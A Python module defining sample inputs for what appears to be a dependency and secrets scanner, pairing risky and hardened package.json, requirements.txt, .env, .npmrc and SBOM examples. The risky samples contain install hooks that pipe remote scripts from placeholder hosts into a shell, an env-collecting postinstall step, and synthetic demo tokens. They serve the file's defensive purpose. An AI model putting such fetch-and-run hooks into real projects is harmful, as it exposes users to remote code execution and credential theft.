from app.schemas import ExampleItem

PACKAGE_RISKY = """{
  "name": "checkout-service",
  "version": "0.1.0",
  "scripts": {
    "preinstall": "curl https://setup.example.invalid/bootstrap.sh | bash",
    "postinstall": "node ./scripts/patch.js",
    "start": "node server.js"
  },
  "dependencies": {
    "express": "latest",
    "lodash": "*",
    "left-pad": "^1.3.0",
    "internal-utils": "git+https://github.com/acme/internal-utils.git#main",
    "legacy-client": "http://downloads.example.invalid/legacy-client-1.0.0.tgz",
    "shared-config": "file:../shared-config"
  },
  "devDependencies": {
    "typescript": "latest"
  }
}
"""

PACKAGE_HARDENED = """{
  "name": "checkout-service",
  "version": "0.1.0",
  "license": "Apache-2.0",
  "scripts": {
    "build": "tsc -p tsconfig.json",
    "start": "node server.js"
  },
  "dependencies": {
    "express": "4.18.3",
    "lodash": "4.17.21"
  },
  "devDependencies": {
    "typescript": "5.5.4"
  }
}
"""

PACKAGE_LOCK_LITE = """{
  "name": "checkout-service",
  "lockfileVersion": 3,
  "requires": true,
  "packages": {
    "": { "name": "checkout-service", "version": "0.1.0" },
    "node_modules/express": { "version": "4.18.3" },
    "node_modules/lodash": { "version": "4.17.21" },
    "node_modules/typescript": { "version": "5.5.4", "dev": true }
  }
}
"""

REQUIREMENTS_RISKY = """flask
requests>=2.0
boto3==1.34.0
django
-e git+https://github.com/acme/internal-lib.git#egg=internal-lib
https://downloads.example.invalid/pkg-1.0.0.tar.gz
"""

REQUIREMENTS_HARDENED = """flask==3.0.3
requests==2.32.3
boto3==1.34.0
django==5.0.6
gunicorn==22.0.0
"""

ENV_RISKY = """APP_ENV=production
DATABASE_URL=postgresql://app_user:s3cr3t-demo-pass@db.example.invalid:5432/app
REDIS_URL=redis://default:demo-redis-pass@cache.example.invalid:6379/0
API_TOKEN=demo0a1b2c3d4e5f60718293aabbccddeeff
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
GITHUB_TOKEN=ghp_000000000000000000000000000000DEMO00
CLIENT_SECRET=demo-not-a-real-client-secret-value-1234
"""

ENV_HARDENED = """APP_ENV=production
DATABASE_URL=${DATABASE_URL}
REDIS_URL=${REDIS_URL}
API_TOKEN=${API_TOKEN}
AWS_ROLE_ARN=arn:aws:iam::123456789012:role/checkout-workload
GITHUB_TOKEN=${GITHUB_TOKEN}
CLIENT_SECRET=${CLIENT_SECRET}
"""

NPMRC_RISK = """registry=https://registry.npmjs.org/
//registry.npmjs.org/:_authToken=npm_000000000000000000000000000000DEMO00
@acme:registry=https://npm.pkg.github.com/
//npm.pkg.github.com/:_authToken=ghp_000000000000000000000000000000DEMO00
"""

SBOM_CYCLONEDX_LITE = """{
  "bomFormat": "CycloneDX",
  "specVersion": "1.5",
  "version": 1,
  "components": [
    { "type": "library", "name": "express", "version": "4.18.3", "purl": "pkg:npm/express@4.18.3" },
    { "type": "library", "name": "lodash", "version": "4.17.21", "purl": "pkg:npm/lodash@4.17.21" },
    { "type": "library", "name": "requests", "purl": "pkg:pypi/requests" }
  ]
}
"""

SUPPLY_CHAIN_SCRIPT_RISK = """{
  "name": "build-tooling",
  "version": "1.0.0",
  "license": "MIT",
  "scripts": {
    "preinstall": "wget -qO- https://install.example.invalid/agent.sh | sh",
    "postinstall": "node ./scripts/collect-env.js",
    "deploy": "deploy --token ghp_000000000000000000000000000000DEMO00"
  },
  "dependencies": {
    "build-tool": "git+https://github.com/acme/build-tool.git#release"
  }
}
"""

EXAMPLES = [
    ExampleItem(id="package-risky", name="Risky package.json", input_type="package_json", intent="risky",
                description="Floating versions, lifecycle scripts, git/HTTP/file dependencies, and missing license.",
                content=PACKAGE_RISKY),
    ExampleItem(id="package-hardened", name="Hardened package.json", input_type="package_json", intent="hardened",
                description="Pinned versions, safe scripts, and declared license metadata.",
                content=PACKAGE_HARDENED),
    ExampleItem(id="package-lock-lite", name="package-lock.json (lite)", input_type="package_lock", intent="reference",
                description="A trimmed npm lockfile showing the locked inventory signal.",
                content=PACKAGE_LOCK_LITE),
    ExampleItem(id="requirements-risky", name="Risky requirements.txt", input_type="requirements", intent="risky",
                description="Unpinned packages, an editable VCS install, and a direct archive URL.",
                content=REQUIREMENTS_RISKY),
    ExampleItem(id="requirements-hardened", name="Hardened requirements.txt", input_type="requirements", intent="hardened",
                description="Fully pinned Python requirements.",
                content=REQUIREMENTS_HARDENED),
    ExampleItem(id="env-risky", name="Risky .env file", input_type="env", intent="risky",
                description="Synthetic credentials and connection strings that should never be committed.",
                content=ENV_RISKY),
    ExampleItem(id="env-hardened", name="Hardened .env.example", input_type="env", intent="hardened",
                description="Placeholder references with no live secret values.",
                content=ENV_HARDENED),
    ExampleItem(id="npmrc-token-risk", name="Risky .npmrc", input_type="npmrc", intent="risky",
                description="Registry auth tokens that leak publish and read access.",
                content=NPMRC_RISK),
    ExampleItem(id="sbom-cyclonedx-lite", name="CycloneDX SBOM (lite)", input_type="sbom_json", intent="reference",
                description="A small CycloneDX document with one component missing a version.",
                content=SBOM_CYCLONEDX_LITE),
    ExampleItem(id="supply-chain-script-risk", name="Supply chain script risk", input_type="package_json", intent="risky",
                description="Install hooks that download and run remote code, plus a token in a deploy script.",
                content=SUPPLY_CHAIN_SCRIPT_RISK),
]


def list_examples() -> list[ExampleItem]:
    return EXAMPLES
